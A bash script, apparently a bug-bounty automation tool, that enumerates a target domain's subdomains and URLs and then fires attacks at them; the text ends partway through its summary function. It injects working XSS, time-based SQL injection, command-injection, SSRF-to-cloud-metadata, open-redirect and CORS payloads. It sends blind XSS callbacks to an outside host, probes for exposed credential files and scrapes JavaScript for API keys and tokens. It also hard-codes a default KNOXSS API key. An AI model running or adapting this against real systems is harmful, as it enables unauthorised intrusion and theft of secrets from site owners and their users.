#!/usr/bin/env bash

#Finding XSS with nuclei

#Tools used

#crt.sh (website)
#jq
#subfinder
#amass
#subzy
#anew
#aquatone & browser
#httpx  ( for sqli / payloads used : https://raw.githubusercontent.com/narasimha5x5/Payloads/main/sqli-sleep10.txt )
#nuclei ( Templates : $MY_TEMPLATES >> xss.yaml, htmli.yaml, lfi.yaml, ssti.yaml, AWS-S3-Bucket-Detect.yaml, oob.yaml, rce.yaml )
#notify
#qsreplace
#kxss >> go install github.com/Emoe/kxss@latest
#waybackurls
#gauplus
#hakrawler
#gospider
#crlfuzz
#Dalfox
#KNOXSS API ( https://knoxss.pro - set KNOXSS_KEY )
#urlencode   >> sudo apt install gridsite-clients
#Gf ( lfi & ssrf patterns )
#uro

#Payloads : https://raw.githubusercontent.com/narasimha5x5/Payloads/main/sqli-sleep10.txt >> ~/payloads/sqli-sleep10.txt

#>>Colors
RED="31"
YELLOW="33"
GREEN="32"
BLUE="34"
BOLDBLUE="\e[1;${BLUE}m"
BOLDRED="\e[1;${RED}m"
BOLDGREEN="\e[1;${GREEN}m"
BOLDYELLOW="\e[1;${YELLOW}m"
ENDCOLOR="\e[0m"

####################################
# ==> CONFIG (override via environment variables)

OUT="${OUTPUT_DIR:-$HOME/output-25}"                     # base output directory
TPL="${TEMPLATES_DIR:-$HOME/nuclei-templates}"           # nuclei-templates root
MY_TEMPLATES="${MY_TEMPLATES:-$TPL/my-templates}"        # custom templates
SQLI="${SQLI_PAYLOADS:-$HOME/payloads/sqli-sleep10.txt}" # time-based sqli payloads
XSS_CALLBACK="${XSS_CALLBACK:-https://xss.report/c/babutesting}" # dalfox blind-xss callback

# KNOXSS API (keep your key private; override with:  export KNOXSS_KEY=...)
KNOXSS_KEY="${KNOXSS_KEY:-42840054-6fba-40f1-b65d-6af9c53d3a01}"
KNOXSS_RATE="${KNOXSS_RATE:-4}"                          # seconds between KNOXSS calls (rate limit)

# Workflow controls (also settable via flags: -j / --only / --skip / --resume)
JOBS="${JOBS:-1}"   # concurrency: 1 = sequential (default), >1 = parallel
ONLY=""             # comma list of stages to run exclusively
SKIP=""             # comma list of stages to skip
RESUME=""           # non-empty = skip stages already completed

# Ordered stage list (this IS the sequential workflow order)
STAGES_ORDER=(subenum takeover screenshot urls js param-xss path-xss knoxss fuzz sqli \
              rce blind-rce htmli open-redirect cors exposures crlf ssti dalfox lfi ssrf \
              nuclei s3)
VALID_STAGES=" ${STAGES_ORDER[*]} "

####################################
# ==> HELPERS

# Pipe text into this to send a notification; no-op (drains stdin) if notify is absent.
_note() {
    if command -v notify >/dev/null 2>&1; then
        notify --silent 2>/dev/null
    else
        cat >/dev/null
    fi
}

# _notify_hit <file> <grep-pattern> <tag> : notify the first matching line in a results file.
_notify_hit() {
    [ -s "$1" ] || return 0
    local line
    line=$(grep -m1 -E "$2" "$1" 2>/dev/null)
    [ -n "$line" ] && printf '%s  [%s]\n' "$line" "$3" | _note
    return 0
}

# Read nuclei/httpx style output on stdin and print the first URL field per line.
_first_url() {
    awk '{ for (k=1;k<=NF;k++) if ($k ~ /^https?:\/\//) { print $k; break } }'
}

# _need_tpl <template-file> : returns 1 (and warns) if the template is missing.
_need_tpl() {
    if [ ! -f "$1" ]; then
        echo -e "${BOLDYELLOW}skip:${ENDCOLOR} template not found -> $1"
        return 1
    fi
    return 0
}

# _has_input <file> : returns 1 (and prints a skip notice) if the stage's input is empty.
_has_input() {
    if [ ! -s "$1" ]; then
        echo -e "${BOLDYELLOW}skip:${ENDCOLOR} no input yet -> $(basename "$1")"
        return 1
    fi
    return 0
}

# _count <file> : line count or 0.
_count() { if [ -f "$1" ]; then wc -l < "$1" | tr -d ' '; else echo 0; fi; }

# _have <tool> : true if an (optional) tool is installed.
_have() { command -v "$1" >/dev/null 2>&1; }

# _preflight : verify required CLI tools + data files before scanning (never installs).
_preflight() {
    local required=(curl jq subfinder amass subzy anew httpx aquatone waybackurls \
                    gauplus hakrawler qsreplace kxss nuclei dalfox crlfuzz ffuf gf)
    local optional=(notify gospider uro urlencode subjs getJS arjun katana dnsx)
    local miss=()

    local t
    for t in "${required[@]}"; do
        command -v "$t" >/dev/null 2>&1 || miss+=("$t")
    done

    if [ "${#miss[@]}" -gt 0 ]; then
        echo -e "${BOLDRED}Missing required tools:${ENDCOLOR} ${miss[*]}"
        echo -e "${BOLDYELLOW}Install the tools above, then re-run. Nothing was scanned.${ENDCOLOR}"
        exit 1
    fi

    for t in "${optional[@]}"; do
        command -v "$t" >/dev/null 2>&1 || echo -e "${BOLDYELLOW}(optional) not found:${ENDCOLOR} $t"
    done

    [ -e "$TPL" ]          || echo -e "${BOLDYELLOW}warning:${ENDCOLOR} nuclei-templates not found -> $TPL"
    [ -e "$MY_TEMPLATES" ] || echo -e "${BOLDYELLOW}warning:${ENDCOLOR} custom templates not found -> $MY_TEMPLATES (xss/lfi/ssti/... stages will be skipped)"
    [ -e "$SQLI" ]         || echo -e "${BOLDYELLOW}warning:${ENDCOLOR} sqli payloads not found -> $SQLI (SQLi stage will be skipped)"
}

####################################
# ==> STAGES

_banner() {

#>>-------output directory + per-domain directory----------<<

mkdir -p "$OUT/$i/vulns" "$OUT/$i/.done"

#>>----reset per-domain timer----<<
SECONDS=0

#>>----BANNER----<<

echo -e "

${BOLDGREEN}Alert${ENDCOLOR}"
echo -e "${BOLDRED}
██████╗ ███████╗
╚════██╗██╔════╝
 █████╔╝███████╗
██╔═══╝ ╚════██║
███████╗███████║
╚══════╝╚══════╝${ENDCOLOR}"

echo -e "☠ ${BOLDGREEN}Launching...🚀
${ENDCOLOR}"

#>>>>>>>>>>>>>|<<<<<<<<<<<<<<

printf "🕵️‍ Scan Started for %s " "$i" | _note

echo -e " ${BOLDGREEN}

🏇 Scan Started for${ENDCOLOR} $i

${BOLDRED}Relax yourself 🛀
${ENDCOLOR}"
}


_sub-enmu() {

#> SUBDOMAIN ENUMERATION

echo -e "🌐 ${BOLDYELLOW}Gathering sub-domains with${ENDCOLOR} ${BOLDRED}crt.sh${ENDCOLOR},${BOLDRED}subfinder${ENDCOLOR} & ${BOLDRED}amass${ENDCOLOR} ...🔍"

curl -s "https://crt.sh/?q=%25.$i&output=json" | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//g' | sort -u | grep -o "\w.*$i" | anew "$OUT/$i/subdomains.txt" 2> /dev/null
echo "$i" | subfinder -silent | httpx --silent | sed -E 's/^\s*.*:\/\///g' | anew "$OUT/$i/subdomains.txt" 2> /dev/null
amass enum -passive -d "$i" | anew "$OUT/$i/subdomains.txt" 2> /dev/null
}

_sub-takeover() {

#> SUBDOMAIN TAKEOVER

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "${BOLDRED}Checking for Subdomain-takeovers${ENDCOLOR}🦹‍♂️"
subzy r --hide_fails --targets "$OUT/$i/subdomains.txt" 2>/dev/null | sed '1,7d' | anew -q "$OUT/$i/vulns/sub-takeover.txt"

_notify_hit "$OUT/$i/vulns/sub-takeover.txt" 'VULNERABLE' 'Vulnerable-Sub_takeover'
}

_screenshot() {
#>>Screenshot-taking<<#

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "${BOLDRED}Working on screenshots...${ENDCOLOR}🏞️"

cat "$OUT/$i/subdomains.txt" | httpx -silent | aquatone -silent -out "$OUT/$i/screenshots"
}

_urls() {
#>>URLs_gathering<<#

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "⏳ ${BOLDYELLOW}URLs collecting from Waybackurls , Gau & hakrawler 🕸️ ${ENDCOLOR}"

cat "$OUT/$i/subdomains.txt" | httpx -silent | anew -q "$OUT/$i/urls.txt"
cat "$OUT/$i/subdomains.txt" | waybackurls | anew -q "$OUT/$i/urls.txt"
cat "$OUT/$i/subdomains.txt" | gauplus -subs -t 50 | anew -q "$OUT/$i/urls.txt"
echo "$i" | httpx -silent | hakrawler -d 10 -subs -t 1000 -u | grep "$i" | anew -q "$OUT/$i/urls.txt"
#cat "$OUT/$i/subdomains.txt" | httpx -silent | while read domain ;do gospider -s $domain -d 10 -c 20 -t 50 -K 3 --no-redirect --js -a -w --sitemap --subs ;done | rev | awk '{print $1}' | rev | sort -u >> "$OUT/$i/gospider-data.txt"
#cat "$OUT/$i/gospider-data.txt" | grep -Eo "(http|https)://[a-zA-Z0-9./?=_%:-]*" | grep "$i/" | anew -q "$OUT/$i/urls.txt"

[ -s "$OUT/$i/urls.txt" ] && cat "$OUT/$i/urls.txt" | grep "?" | grep "=" | qsreplace | grep "$i" | awk -F'?|=&|=' '{for(i=2;i<NF;i++) print $1 "?" $i "="}' | sort -u | anew -q "$OUT/$i/param-urls.txt"

#>>---Optional: discover hidden parameters with arjun (skips if not installed)---<<#
if _have arjun; then
    echo -e "${BOLDYELLOW}Discovering hidden params with arjun...${ENDCOLOR}🔎"
    cat "$OUT/$i/subdomains.txt" | httpx -silent -nc | head -30 | while IFS= read -r u; do
        arjun -u "$u" -q -oT /dev/stdout 2>/dev/null
    done | grep -aE '^https?://' | grep "$i" | anew -q "$OUT/$i/param-urls.txt"
fi


#>>---Testing URLs with KXSS---<<#
echo -e "${BOLDRED}KXSS on duty ${ENDCOLOR} 🤗"

[ -s "$OUT/$i/param-urls.txt" ] && cat "$OUT/$i/param-urls.txt" | kxss | awk '{print $2}' | sort -u | anew -q "$OUT/$i/vulns/kxss-output.txt"
}

_param-xss() {
#>>---------Param-based-XSS-------<<
#using this three payloads 👇
 #1) "><script>confirm(25)</script>
 #2) "><img src=x onerror=confirm(25)>
 #3) ">/><svg/onload=confirm(25)>

_has_input "$OUT/$i/vulns/kxss-output.txt" || return 0

echo -e "${BOLDRED}Checking for param based XSS ${ENDCOLOR}🎯"
#using curl
cat "$OUT/$i/vulns/kxss-output.txt" | awk -F? 'NF==1 { s[$1] } NF>1  { split($2,q,"&"); for (i in q) d[$1][q[i]] } END   { for (u in d) {c=""; for (i in d[u]) c=(c "&" i); print u "?" substr(c,2)}; for (u in s) print u }' | qsreplace '"><script>confirm(25)</script>' | while read host ;do curl --silent --path-as-is --insecure "$host" | grep -qs '<script>confirm(25)</script>' && echo "$host" >> "$OUT/$i/vulns/param-xss.txt" || echo -e "$host" ;done | qsreplace '"><img src=x onerror=confirm(25)>' | while read host ;do curl --silent --path-as-is --insecure "$host" | grep -qs '<img src=x onerror=confirm(25)>' && echo "$host" >> "$OUT/$i/vulns/param-xss.txt" || echo -e "$host" ;done | qsreplace "\">/><svg/onload=confirm(25)>" | while read host ;do curl --silent --path-as-is --insecure "$host" | grep -qs '<svg/onload=confirm(25)>' && echo "$host" >> "$OUT/$i/vulns/param-xss.txt" || echo -e "$host" ;done | qsreplace >> "$OUT/$i/vulns/xss-fails.txt"

# de-dup outputs so re-runs don't pile up
[ -f "$OUT/$i/vulns/param-xss.txt" ] && sort -u -o "$OUT/$i/vulns/param-xss.txt" "$OUT/$i/vulns/param-xss.txt"
[ -f "$OUT/$i/vulns/xss-fails.txt" ] && sort -u -o "$OUT/$i/vulns/xss-fails.txt" "$OUT/$i/vulns/xss-fails.txt"

_notify_hit "$OUT/$i/vulns/param-xss.txt" '^https?://' 'Vulnerable-XSS'
}

_path-xss() {
#>>---------Path-based-XSS--------<<

_has_input "$OUT/$i/urls.txt" || return 0
_need_tpl "$MY_TEMPLATES/xss.yaml" || return 0

echo -e "${BOLDRED}Checking for path based XSS ${ENDCOLOR}🎯"

cat "$OUT/$i/urls.txt" | cut -d '?' -f 1 | sort -u | sed 's:/\?$:/:g' | sort -u | grep "$i" | nuclei -t "$MY_TEMPLATES/xss.yaml" -silent | _first_url | anew -q "$OUT/$i/vulns/path-xss.txt"

_notify_hit "$OUT/$i/vulns/path-xss.txt" '^https?://' 'Vulnerable-path_XSS'
}

_knoxss() {
#>>--------XSS via KNOXSS API--------<<
# Uses the KNOXSS pro API. NOTE: this consumes your (limited) KNOXSS API quota.
# Skip it with:  --skip knoxss

[ -n "$KNOXSS_KEY" ] || { echo -e "${BOLDYELLOW}skip:${ENDCOLOR} KNOXSS_KEY not set"; return 0; }

# Prefer the reflected-param candidates (kxss) to conserve API quota; else fall back.
local infile="$OUT/$i/vulns/kxss-output.txt"
[ -s "$infile" ] || infile="$OUT/$i/param-urls.txt"
_has_input "$infile" || return 0

echo -e "${BOLDRED}Checking XSS with KNOXSS API ${ENDCOLOR}🅺 ${BOLDYELLOW}(uses API quota)${ENDCOLOR}"

local out="$OUT/$i/vulns/knoxss.txt"
local line encoded
while IFS= read -r line; do
    [ -n "$line" ] || continue
    # Encode & -> %26 for the KNOXSS API
    encoded=$(printf '%s' "$line" | sed 's/&/%26/g')
    curl -s https://api.knoxss.pro \
        -d "target=$encoded&new=1" \
        -H "X-API-KEY: $KNOXSS_KEY" \
      | grep PoC \
      | grep -vE '"PoC": *(null|"none"|"")' \
      | sed 's/.*"PoC": "\(.*\)".*/PoC: \1/' \
      | anew -q "$out"
    # Respect KNOXSS rate limit
    sleep "$KNOXSS_RATE"
done < "$infile"

_notify_hit "$out" 'PoC' 'Vulnerable-XSS-KNOXSS'
}

_SQLi() {
#>>--------SQLi test with httpx (time-based)--------<<
#param and path
_has_input "$OUT/$i/param-urls.txt" || _has_input "$OUT/$i/urls.txt" || return 0
if [ ! -f "$SQLI" ]; then
    echo -e "${BOLDYELLOW}skip:${ENDCOLOR} sqli payloads not found -> $SQLI"
    return 0
fi

echo -e "${BOLDRED}Checking for SQL ${ENDCOLOR}💉"

# param-based: substitute each payload into the query values
if [ -s "$OUT/$i/param-urls.txt" ]; then
    while IFS= read -r payload; do
        [ -n "$payload" ] && qsreplace "$payload" < "$OUT/$i/param-urls.txt"
    done < "$SQLI" >> "$OUT/$i/vulns/tmp-sqli.txt" 2> /dev/null
fi

# path-based: append each payload (spaces URL-encoded) to every base path
if [ -s "$OUT/$i/urls.txt" ]; then
    cut -d '?' -f 1 "$OUT/$i/urls.txt" | sort -u | sed 's:/\?$:/:g' | sort -u > "$OUT/$i/vulns/path-tmp-sqli.txt"
    while IFS= read -r base; do
        [ -n "$base" ] || continue
        while IFS= read -r payload; do
            [ -n "$payload" ] && printf '%s%s\n' "$base" "${payload// /%20}"
        done < "$SQLI"
    done < "$OUT/$i/vulns/path-tmp-sqli.txt" >> "$OUT/$i/vulns/tmp-sqli.txt"
    rm -f "$OUT/$i/vulns/path-tmp-sqli.txt"
fi

if [ -s "$OUT/$i/vulns/tmp-sqli.txt" ]; then
    httpx -l "$OUT/$i/vulns/tmp-sqli.txt" -timeout 20 -rt -mrt '>10' | awk '{print $1}' | anew -q "$OUT/$i/vulns/sqli.txt"
    rm -f "$OUT/$i/vulns/tmp-sqli.txt"
fi

_notify_hit "$OUT/$i/vulns/sqli.txt" '^https?://' 'Vulnerable-SQLi'
}

_rce() {
_has_input "$OUT/$i/param-urls.txt" || return 0
_need_tpl "$MY_TEMPLATES/rce.yaml" || return 0

echo -e "${BOLDRED}Checking for RCE ${ENDCOLOR}👨‍💻"
cat "$OUT/$i/param-urls.txt" | nuclei -nc -t "$MY_TEMPLATES/rce.yaml" -silent | anew -q "$OUT/$i/vulns/rce.txt"
_notify_hit "$OUT/$i/vulns/rce.txt" 'http' 'Vulnerable-RCE'
}

_blind-rce() {
_has_input "$OUT/$i/param-urls.txt" || return 0

echo -e "${BOLDRED}Checking for Blind-RCE ${ENDCOLOR}🦹‍♂️"
cat "$OUT/$i/param-urls.txt" | qsreplace "& ping -c 12 127.0.0.1 &" > "$OUT/$i/vulns/tmp-b-rce.txt"
[ -s "$OUT/$i/vulns/tmp-b-rce.txt" ] && ffuf -u FUZZ -w "$OUT/$i/vulns/tmp-b-rce.txt" -s -ft "<11000" -timeout "13" | anew -q "$OUT/$i/vulns/blind-rce.txt"
rm -f "$OUT/$i/vulns/tmp-b-rce.txt"
_notify_hit "$OUT/$i/vulns/blind-rce.txt" 'http' 'Vulnerable-Blind-RCE'
}

_htmli() {
_has_input "$OUT/$i/vulns/xss-fails.txt" || return 0
_need_tpl "$MY_TEMPLATES/htmli.yaml" || return 0

echo -e "${BOLDRED}Checking for HTMLi ${ENDCOLOR}💉"

cat "$OUT/$i/vulns/xss-fails.txt" | nuclei -t "$MY_TEMPLATES/htmli.yaml" -silent | _first_url | anew -q "$OUT/$i/vulns/htmli.txt"
_notify_hit "$OUT/$i/vulns/htmli.txt" '^https?://' 'Vulnerable-HTMLi'
}

_open-redirect() {
#>>--------Open redirect----------<<

_has_input "$OUT/$i/param-urls.txt" || return 0

echo -e "${BOLDRED}Checking for Open redirect ${ENDCOLOR}🔀"

local out="$OUT/$i/vulns/Url-redirect.txt" p
# multiple bypass payloads catch more filters
for p in "https://evil.com" "//evil.com" "https:/evil.com" "https:evil.com" "/%09/evil.com" "https://evil.com%2f%2f" "https://evil%E3%80%82com"; do
    cat "$OUT/$i/param-urls.txt" | qsreplace "$p" | httpx -silent -location -nc -t 200 2>/dev/null | grep -aiE '\[https?:/+[^]]*evil|\[/+evil\.com|location: *[^ ]*evil' | awk '{print $1}' | anew -q "$out"
done

_notify_hit "$out" '^https?://' 'Vulnerable-URL_redirect'
}

_CRLF() {
#>>--------CRLF------------<<

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "${BOLDRED}Checking for CRLF ${ENDCOLOR}💤"

crlfuzz -l "$OUT/$i/subdomains.txt" -c 60 -s | anew -q "$OUT/$i/vulns/crlf.txt"

_notify_hit "$OUT/$i/vulns/crlf.txt" 'http' 'Vulnerable-CRLF'
}

_SSTI() {
#>>--------SSTI------------<<
#param and path

_has_input "$OUT/$i/urls.txt" || _has_input "$OUT/$i/param-urls.txt" || return 0
_need_tpl "$MY_TEMPLATES/ssti.yaml" || return 0

echo -e "${BOLDRED}Checking for SSTI ${ENDCOLOR}💉"

url=$( { cut -d '?' -f 1 "$OUT/$i/urls.txt" 2>/dev/null | sort -u | sed 's:/\?$:/:g' | sort -u ; cat "$OUT/$i/param-urls.txt" 2>/dev/null ; } )
echo "$url" | nuclei -t "$MY_TEMPLATES/ssti.yaml" -silent | _first_url | anew -q "$OUT/$i/vulns/ssti.txt"

_notify_hit "$OUT/$i/vulns/ssti.txt" '^https?://' 'Vulnerable-SSTI'
}

_dalfox() {
#>>--------Dalfox rechecking failed xss urls----<<

_has_input "$OUT/$i/vulns/xss-fails.txt" || return 0

echo -e "${BOLDBLUE}Dalfox rechecking failed XSS urls${ENDCOLOR} 🦊"

cat "$OUT/$i/vulns/xss-fails.txt" | dalfox pipe -b "${XSS_CALLBACK}?dalfox" --no-color -S -H "X-Bugbounty: Testing" -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.77 Safari/537.36" | anew -q "$OUT/$i/vulns/dalfox-results.txt"

 [ -s "$OUT/$i/vulns/dalfox-results.txt" ] && head -1 "$OUT/$i/vulns/dalfox-results.txt" | xargs -I@ echo "Dal🦊 results : @   #Check more here  >> $i " | _note
}

#>>--------Blind XSS User-agent place-----------<<

#cat "$OUT/$i/param-urls.txt" | xargs -n 1 curl -H $'User-Agent:\'>\"></title></style></textarea></script><script src=https://xss.report/c/babutesting?useragent.via.25.sh></script>'

_lfi() {
#>>--------LFi----------<<

_has_input "$OUT/$i/param-urls.txt" || return 0
_need_tpl "$MY_TEMPLATES/lfi.yaml" || return 0

echo -e "${BOLDRED}Checking for LFI ${ENDCOLOR}📂"

cat "$OUT/$i/param-urls.txt" | gf lfi | nuclei -t "$MY_TEMPLATES/lfi.yaml" -silent | _first_url | anew -q "$OUT/$i/vulns/lfi.txt"

_notify_hit "$OUT/$i/vulns/lfi.txt" '^https?://' 'Vulnerable-LFi'
}

_SSRF() {
#>>--------SSRF---------<<

_has_input "$OUT/$i/param-urls.txt" || return 0

echo -e "${BOLDRED}Checking for SSRF ${ENDCOLOR}🔦"

cat "$OUT/$i/param-urls.txt" | gf ssrf | qsreplace "http://169.254.169.254/latest/meta-data/hostname" | httpx -silent -match-string compute.internal -t 200 | anew -q "$OUT/$i/vulns/ssrf.txt"

_notify_hit "$OUT/$i/vulns/ssrf.txt" 'http' 'Vulnerable-SSRF'
}

_nuclei() {
#> NUCLEI SCAN

#nuclei -update -silent
#nuclei -ut -silent

_has_input "$OUT/$i/subdomains.txt" || return 0
if [ ! -e "$TPL" ]; then
    echo -e "${BOLDYELLOW}skip:${ENDCOLOR} nuclei-templates not found -> $TPL"
    return 0
fi

mkdir -p "$OUT/$i/nuclei-results"

echo -e "⚛️ ${BOLDYELLOW} Nuclei running...🤖 ${ENDCOLOR}"

nuclei -l "$OUT/$i/subdomains.txt" -t "$TPL/" -nc -s info -c 200 -rl 200 -silent | anew -q "$OUT/$i/nuclei-results/info.txt"
nuclei -l "$OUT/$i/subdomains.txt" -t "$TPL/" -nc -s low -c 200 -rl 200 -silent | anew -q "$OUT/$i/nuclei-results/low.txt"
nuclei -l "$OUT/$i/subdomains.txt" -t "$TPL/" -nc -s medium -c 200 -rl 200 -silent | anew -q "$OUT/$i/nuclei-results/medium.txt"
nuclei -l "$OUT/$i/subdomains.txt" -t "$TPL/" -nc -s high -c 200 -rl 200 -silent | anew -q "$OUT/$i/nuclei-results/high.txt"
nuclei -l "$OUT/$i/subdomains.txt" -t "$TPL/" -nc -s critical -c 200 -rl 200 -silent | anew -q "$OUT/$i/nuclei-results/critical.txt"

echo " ⚛️ Check Nuclei results >> $i" | _note
}

_s3() {

#>>---Aws S3 Bucket finding---<<#

_has_input "$OUT/$i/urls.txt" || return 0

echo -e "${BOLDRED}Checking for AWS-S3 ${ENDCOLOR}🪣"

if _need_tpl "$MY_TEMPLATES/AWS-S3-Bucket-Detect.yaml"; then
    cat "$OUT/$i/urls.txt" | nuclei -nc -t "$MY_TEMPLATES/AWS-S3-Bucket-Detect.yaml" -silent -rl 300 | anew -q "$OUT/$i/vulns/s3-buckets-nuclei.txt"
fi

grep -RPo "([a-z0-9.-]+\.s3.amazonaws.com)|([a-z0-9.-]+\.s3[a-z0-9.-]+\.amazonaws.com)|(s3.amazonaws.com/[a-z0-9._-]+)|(s3[a-z0-9.-]+\.amazonaws.com/[a-z0-9._-]+)" "$OUT/$i/" 2>/dev/null | grep -Po "([a-z0-9.-]+\.s3.amazonaws.com)|([a-z0-9.-]+\.s3[a-z0-9.-]+\.amazonaws.com)|(s3.amazonaws.com/[a-z0-9._-]+)|(s3[a-z0-9.-]+\.amazonaws.com/[a-z0-9._-]+)" | sort -u > "$OUT/$i/vulns/temp-buckets.txt"

cat "$OUT/$i/vulns/temp-buckets.txt" 2>/dev/null | grep "/" | cut -d/ -f2- | sed -nr '/^.{3,64}$/p' | awk '/[^0-9]/' | anew "$OUT/$i/vulns/s3-buckets.txt"  #it saves after "/" bucket name

cat "$OUT/$i/vulns/temp-buckets.txt" 2>/dev/null | egrep -v '/' | rev | awk '{print $NF}' FS=3s.  | rev | sed -nr '/^.{3,64}$/p' | awk '/[^0-9]/' | anew "$OUT/$i/vulns/s3-buckets.txt"  #it saves normal bucket names

rm -f "$OUT/$i/vulns/temp-buckets.txt"

[ -s "$OUT/$i/vulns/s3-buckets.txt" ] && head -1 "$OUT/$i/vulns/s3-buckets.txt" | xargs -I@ echo "S3-🪣 :  @   #Check more here >> $i " | _note

#it removes empty results txt files
find "$OUT/$i/vulns/" -type f -empty -delete 2>/dev/null
}

_js() {
#>>--------JS recon: endpoints + secrets--------<<
# Expands attack surface by pulling in-scope URLs out of JS back into the scan,
# and flags hard-coded secrets/keys. Optional helpers: subjs, getJS.

_has_input "$OUT/$i/urls.txt" || return 0

echo -e "${BOLDRED}Harvesting JavaScript (endpoints + secrets) ${ENDCOLOR}📜"

local d="$OUT/$i" jsurls="$OUT/$i/js-urls.txt"

grep -aiE '\.js([?#]|$)' "$d/urls.txt" | httpx -silent -mc 200 -nc | anew -q "$jsurls"
_have subjs && cat "$d/urls.txt"        | subjs 2>/dev/null | httpx -silent -mc 200 -nc | anew -q "$jsurls"
_have getJS && cat "$d/subdomains.txt"  | getJS --complete 2>/dev/null | httpx -silent -mc 200 -nc | anew -q "$jsurls"

if [ ! -s "$jsurls" ]; then echo -e "${BOLDYELLOW}skip:${ENDCOLOR} no JS files found"; return 0; fi

local bodies; bodies=$(mktemp)
while IFS= read -r j; do curl -s --max-time 15 --insecure "$j"; echo; done < "$jsurls" > "$bodies"

# in-scope absolute URLs found in JS -> feed back into the scan
grep -aoE 'https?://[A-Za-z0-9._~:/?#@!$&()*+,;=%-]+' "$bodies" | grep "$i" | anew -q "$d/urls.txt"
# refresh param-urls so downstream injection stages test the newly-found endpoints too
[ -s "$d/urls.txt" ] && cat "$d/urls.txt" | grep "?" | grep "=" | qsreplace | grep "$i" | awk -F'?|=&|=' '{for(i=2;i<NF;i++) print $1 "?" $i "="}' | sort -u | anew -q "$d/param-urls.txt"

# relative paths (noisy, for manual review)
grep -aoE '/[A-Za-z0-9._~/-]{3,}' "$bodies" | sort -u | anew -q "$d/js-endpoints.txt"

# high-signal secrets / keys
local pat='(AIza[0-9A-Za-z_-]{35}|sk_live_[0-9a-zA-Z]{20,}|ghp_[0-9A-Za-z]{36}|xox[baprs]-[0-9A-Za-z-]{10,}|(aws_access_key_id|aws_secret_access_key|api[_-]?key|apikey|access[_-]?token|auth[_-]?token|client[_-]?secret|private[_-]?key|x-api-key)[^A-Za-z0-9]{1,4}[A-Za-z0-9_.-]{6,})'
grep -aoiE "$pat" "$bodies" | sort -u | anew -q "$d/vulns/js-secrets.txt"

rm -f "$bodies"
_notify_hit "$d/vulns/js-secrets.txt" '.' 'Possible-Secret-in-JS'
}

_fuzz() {
#>>--------Active param fuzzing (nuclei DAST)--------<<
# Runs nuclei's fuzzing/DAST templates against parameterized URLs: reflected XSS,
# SQLi, SSTI, LFI, open-redirect, etc. Big finder, uses nuclei you already have.

_has_input "$OUT/$i/param-urls.txt" || return 0
if [ ! -e "$TPL" ]; then echo -e "${BOLDYELLOW}skip:${ENDCOLOR} nuclei-templates not found -> $TPL"; return 0; fi

echo -e "${BOLDRED}Nuclei DAST fuzzing on parameters ${ENDCOLOR}🧪"

nuclei -l "$OUT/$i/param-urls.txt" -dast -nc -silent -rl 200 2>/dev/null | anew -q "$OUT/$i/vulns/nuclei-fuzz.txt"

_notify_hit "$OUT/$i/vulns/nuclei-fuzz.txt" 'http' 'Vulnerable-Fuzz'
}

_cors() {
#>>--------CORS misconfiguration--------<<

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "${BOLDRED}Checking for CORS misconfig ${ENDCOLOR}🧬"

local out="$OUT/$i/vulns/cors.txt" hdr acao acac
cat "$OUT/$i/subdomains.txt" | httpx -silent -nc | while IFS= read -r u; do
    hdr=$(curl -s -o /dev/null -D - --max-time 10 --insecure -H "Origin: https://evil.com" "$u")
    acao=$(printf '%s' "$hdr" | grep -i '^access-control-allow-origin:'      | tr -d '\r' | head -1)
    acac=$(printf '%s' "$hdr" | grep -i '^access-control-allow-credentials:' | tr -d '\r' | head -1)
    if printf '%s' "$acao" | grep -qiE 'evil\.com|: *null'; then
        printf '%s  [%s] [%s]\n' "$u" "$acao" "$acac" | anew -q "$out"
    fi
done

_notify_hit "$out" 'http' 'Vulnerable-CORS'
}

_exposures() {
#>>--------Exposed files / panels--------<<

_has_input "$OUT/$i/subdomains.txt" || return 0

echo -e "${BOLDRED}Checking for exposed files & panels ${ENDCOLOR}🗝️"

local out="$OUT/$i/vulns/exposures.txt"
local paths="/.git/config,/.git/HEAD,/.env,/.env.local,/.svn/entries,/.DS_Store,/config.json,/config.php.bak,/.htpasswd,/docker-compose.yml,/.gitlab-ci.yml,/server-status,/actuator,/actuator/health,/actuator/env,/phpinfo.php,/info.php,/wp-config.php.bak,/.aws/credentials,/backup.zip,/backup.sql,/dump.sql"

cat "$OUT/$i/subdomains.txt" | httpx -silent -nc -path "$paths" -mc 200,401,403 -title -sc -cl -t 100 2>/dev/null | anew -q "$out"

_notify_hit "$out" 'http' 'Possible-Exposure'
}

_summary() {
#>>--------Findings summary--------<<
local v="$OUT/$i/vulns" s="$OUT/$i/summary.txt"
{
    echo "================ Summary : $i ================"
    printf '%-18s %s\n' "subdomains"  "$(_count "$OUT/$i/subdomains.txt")"
    printf '%-18s %s\n' "urls"        "$(_count "$OUT/$i/urls.txt")"
    printf '%-18s %s\n' "param-urls"  "$(_count "$OUT/$i/param-urls.txt")"
    echo "---------------- findings -------------------"
    printf '%-18s %s\n' "sub-takeover" "$(grep -c VULNERABLE "$v/sub-takeover.txt" 2>/dev/null || echo 0)"
    printf '%-18s %s\n' "param-xss"    "$(_count "$v/param-xss.txt")"
    printf '%-18s %s\n' "path-xss"     "$(_count "$v/path-xss.txt")"
    printf '%-18s %s\n' "knoxss"       "$(_count "$v/knoxss.txt")"
    printf '%-18s %s\n' "sqli"         "$(_count "$v/sqli.txt")"
    printf '%-18s %s\n' "rce"          "$(_count "$v/rce.txt")"
    printf '%-18s %s\n' "blind-rce"    "$(_count "$v/blind-rce.txt")"
    printf '%-18s %s\n' "htmli"        "$(_count "$v/htmli.txt")"
    printf '%-18s %s\n' "open-redirect" "$(_count "$v/Url-redirect.txt")"
    printf '%-18s %s\n' "crlf"         "$(_count "$v/crlf.txt")"
    printf '%-18s %s\n' "ssti"         "$(_count "$v/ssti.txt")"
    printf '%-18s %s\n' "lfi"          "$(_count "$v/lfi.txt")"
    printf '%-18s %s\n' "ssrf"         "$(_count "$v/ssrf.txt")"
    printf '%-18s %s\n' "dalfox"       "$(_count "$v/dalfox-results.txt")"
    printf '%-18s %s\n' "s3-buckets"   "$(_count "$v/s3-buckets.txt")"
    printf '%-18s %s\n' "cors"         "$(_count "$v/cors.txt")"
    printf '%-18s %s\n' "exposures"    "$(_count "$v/exposures.txt")"
